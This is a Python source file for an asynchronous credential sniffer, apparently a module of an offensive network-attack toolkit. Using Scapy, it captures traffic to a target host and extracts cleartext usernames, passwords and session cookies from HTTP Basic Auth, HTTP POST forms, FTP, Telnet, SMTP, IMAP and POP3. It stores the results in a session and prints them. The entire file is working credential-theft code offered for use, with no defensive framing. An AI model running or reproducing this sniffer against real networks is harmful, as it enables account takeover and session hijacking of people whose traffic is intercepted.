"""Async credential extractor — HTTP, FTP, Telnet, SMTP, IMAP, POP3, cookies."""

from __future__ import annotations

import asyncio
import base64
import re
import time
from collections import defaultdict
from typing import Dict, List, Optional, TYPE_CHECKING

from rich.console import Console

if TYPE_CHECKING:
    from core.session import Session, CapturedCredential

console = Console()

# Protocol port map for quick filter routing
PROTO_PORTS: Dict[int, str] = {
    21:   "FTP",
    23:   "TELNET",
    25:   "SMTP",
    80:   "HTTP",
    110:  "POP3",
    143:  "IMAP",
    8080: "HTTP",
}

# Regex patterns for cleartext credential extraction
RE_HTTP_AUTH    = re.compile(rb"Authorization:\s*Basic\s+([\w+/=]+)", re.I)
RE_HTTP_POST    = re.compile(
    rb"(?:user(?:name)?|login|email|uid|acct|account)[\w]*[=:]\s*([\w@.+-]+).*?"
    rb"(?:pass(?:word)?|pwd|passwd|secret)[\w]*[=:]\s*([\S]+)",
    re.I | re.S,
)
RE_HTTP_COOKIE  = re.compile(rb"Cookie:\s*(.*?)(?:\r\n|\n)", re.I)
RE_FTP_USER     = re.compile(rb"USER\s+(\S+)", re.I)
RE_FTP_PASS     = re.compile(rb"PASS\s+(\S+)", re.I)
RE_SMTP_AUTH    = re.compile(rb"AUTH\s+(?:PLAIN|LOGIN)\s*([\w+/=]*)", re.I)
RE_IMAP_LOGIN   = re.compile(rb"\w+\s+LOGIN\s+\"?([\S]+?)\"?\s+\"?([\S]+?)\"?(?:\r\n|\n)", re.I)
RE_POP3_USER    = re.compile(rb"USER\s+(\S+)", re.I)
RE_POP3_PASS    = re.compile(rb"PASS\s+(\S+)", re.I)


class CredentialSniffer:
    """
    Async credential sniffer using Scapy's AsyncSniffer.

    Extracts cleartext credentials from HTTP, FTP, Telnet, SMTP, IMAP, POP3
    traffic. Credentials are pushed to session.captured_creds and the live
    PRISM dashboard queue.

    AsyncSniffer runs in a background thread. Credentials are forwarded to
    the asyncio event loop via asyncio.run_coroutine_threadsafe().
    """

    def __init__(self, session: "Session") -> None:
        self.session = session
        self._stop_event = asyncio.Event()
        self._cred_queue: asyncio.Queue = asyncio.Queue()
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._sniffer = None
        self._ftp_state: Dict[str, dict] = defaultdict(dict)
        self._telnet_buf: Dict[str, bytes] = defaultdict(bytes)

    async def start(self) -> None:
        """Start sniffing until stop() is called or Ctrl+C."""
        from scapy.all import AsyncSniffer

        self._loop = asyncio.get_event_loop()
        self.session.attacks_run.append("credential_sniffer")
        bpf = f"tcp and host {self.session.target_ip}" if self.session.target_ip else "tcp"

        self._sniffer = AsyncSniffer(
            iface=self.session.iface or None,
            filter=bpf,
            prn=self._packet_callback,
            store=False,
        )
        self._sniffer.start()
        console.print("  [green]✓ Credential sniffer running[/green]")

        try:
            while not self._stop_event.is_set():
                try:
                    cred = await asyncio.wait_for(self._cred_queue.get(), timeout=0.5)
                    await self._handle_credential(cred)
                except asyncio.TimeoutError:
                    pass
        finally:
            if self._sniffer and self._sniffer.running:
                self._sniffer.stop()

    async def stop(self) -> None:
        """Signal the sniffer coroutine to exit."""
        self._stop_event.set()

    def _packet_callback(self, pkt) -> None:
        """Called from Scapy's sniffer thread — bridge to asyncio queue."""
        if self._loop is None:
            return
        try:
            creds = self._extract_credentials(pkt)
            for cred in creds:
                asyncio.run_coroutine_threadsafe(
                    self._cred_queue.put(cred), self._loop
                )
                self.session.stats.total_captured += 1
        except Exception:
            pass

    async def _handle_credential(self, cred: "CapturedCredential") -> None:
        """Log and store a captured credential."""
        self.session.add_credential(cred)
        console.print(
            f"  [bold red][CRED][/bold red] {cred.protocol} "
            f"[yellow]{cred.username}[/yellow] / [red]{cred.password}[/red] "
            f"@ {cred.url}"
        )

    def _extract_credentials(self, pkt) -> List["CapturedCredential"]:
        """Route packet to the appropriate protocol parser."""
        from scapy.all import TCP, Raw
        from core.session import CapturedCredential

        if not pkt.haslayer(TCP) or not pkt.haslayer(Raw):
            return []

        tcp = pkt[TCP]
        payload = bytes(pkt[Raw].load)
        src_ip = pkt.sprintf("%IP.src%")
        sport = tcp.sport
        dport = tcp.dport
        creds: List[CapturedCredential] = []

        # Route by destination port (client → server)
        if dport == 21 or sport == 21:
            creds += self._parse_ftp(payload, src_ip)
        elif dport == 23 or sport == 23:
            creds += self._parse_telnet(payload, src_ip)
        elif dport in (25, 465, 587):
            creds += self._parse_smtp(payload, src_ip)
        elif dport == 110:
            creds += self._parse_pop3(payload, src_ip)
        elif dport == 143:
            creds += self._parse_imap(payload, src_ip)
        elif dport in (80, 8080) or sport in (80, 8080):
            creds += self._parse_http(payload, src_ip)

        return creds

    # ── Protocol Parsers ───────────────────────────────────────────────────

    def _parse_http(self, payload: bytes, src_ip: str) -> list:
        from core.session import CapturedCredential
        found = []

        # HTTP Basic Auth
        m = RE_HTTP_AUTH.search(payload)
        if m:
            try:
                decoded = base64.b64decode(m.group(1)).decode(errors="replace")
                if ":" in decoded:
                    user, pwd = decoded.split(":", 1)
                    url = self._extract_http_host(payload)
                    c = CapturedCredential("HTTP-Basic", url, user, pwd, source_ip=src_ip)
                    found.append(c)
            except Exception:
                pass

        # HTTP POST form data
        if b"POST" in payload or b"application/x-www-form-urlencoded" in payload:
            m2 = RE_HTTP_POST.search(payload)
            if m2:
                url = self._extract_http_host(payload)
                user = m2.group(1).decode(errors="replace")
                pwd  = m2.group(2).decode(errors="replace").split("&")[0].split("\r")[0]
                c = CapturedCredential("HTTP-POST", url, user, pwd, source_ip=src_ip)
                found.append(c)

        # Session cookies
        m3 = RE_HTTP_COOKIE.search(payload)
        if m3 and len(m3.group(1)) > 8:
            url = self._extract_http_host(payload)
            cookie_val = m3.group(1).decode(errors="replace")[:120]
            c = CapturedCredential("HTTP-Cookie", url, "[cookie]", cookie_val, source_ip=src_ip)
            found.append(c)
            self.session.stats.http_captured += 1

        return found

    def _extract_http_host(self, payload: bytes) -> str:
        m = re.search(rb"Host:\s*(\S+)", payload, re.I)
        if m:
            return m.group(1).decode(errors="replace")
        path_m = re.search(rb"(?:GET|POST|PUT)\s+(\S+)", payload)
        return path_m.group(1).decode(errors="replace") if path_m else "unknown"

    def _parse_ftp(self, payload: bytes, src_ip: str) -> list:
        from core.session import CapturedCredential
        found = []
        state = self._ftp_state[src_ip]

        m_user = RE_FTP_USER.search(payload)
        if m_user:
            state["user"] = m_user.group(1).decode(errors="replace")

        m_pass = RE_FTP_PASS.search(payload)
        if m_pass and "user" in state:
            pwd = m_pass.group(1).decode(errors="replace")
            c = CapturedCredential("FTP", src_ip, state["user"], pwd, source_ip=src_ip)
            found.append(c)
            self.session.stats.ftp_captured += 1
            del state["user"]

        return found

    def _parse_telnet(self, payload: bytes, src_ip: str) -> list:
        from core.session import CapturedCredential
        buf = self._telnet_buf[src_ip]
        # Strip IAC negotiation bytes (0xFF 0xXX 0xXX)
        filtered = re.sub(rb"\xff[\xfb-\xfe].", b"", payload)
        buf += filtered
        self._telnet_buf[src_ip] = buf[-512:]

        # Look for login: / Password: sequences
        m = re.search(rb"login:\s*(\w+).*?(?:assword|Password):\s*(\S+)", buf, re.S | re.I)
        if m:
            user = m.group(1).decode(errors="replace")
            pwd  = m.group(2).decode(errors="replace")
            self._telnet_buf[src_ip] = b""
            return [CapturedCredential("TELNET", src_ip, user, pwd, source_ip=src_ip)]
        return []

    def _parse_smtp(self, payload: bytes, src_ip: str) -> list:
        from core.session import CapturedCredential
        m = RE_SMTP_AUTH.search(payload)
        if not m or not m.group(1):
            return []
        try:
            decoded = base64.b64decode(m.group(1)).decode(errors="replace")
            parts = [p for p in decoded.split("\x00") if p]
            if len(parts) >= 2:
                return [CapturedCredential("SMTP", src_ip, parts[0], parts[-1], source_ip=src_ip)]
        except Exception:
            pass
        return []

    def _parse_imap(self, payload: bytes, src_ip: str) -> list:
        from core.session import CapturedCredential
        m = RE_IMAP_LOGIN.search(payload)
        if m:
            user = m.group(1).decode(errors="replace")
            pwd  = m.group(2).decode(errors="replace")
            return [CapturedCredential("IMAP", src_ip, user, pwd, source_ip=src_ip)]
        return []

    def _parse_pop3(self, payload: bytes, src_ip: str) -> list:
        from core.session import CapturedCredential
        state = self._ftp_state[f"pop3_{src_ip}"]
        mu = RE_POP3_USER.search(payload)
        if mu:
            state["user"] = mu.group(1).decode(errors="replace")
        mp = RE_POP3_PASS.search(payload)
        if mp and "user" in state:
            pwd = mp.group(1).decode(errors="replace")
            c = CapturedCredential("POP3", src_ip, state["user"], pwd, source_ip=src_ip)
            del state["user"]
            return [c]
        return []
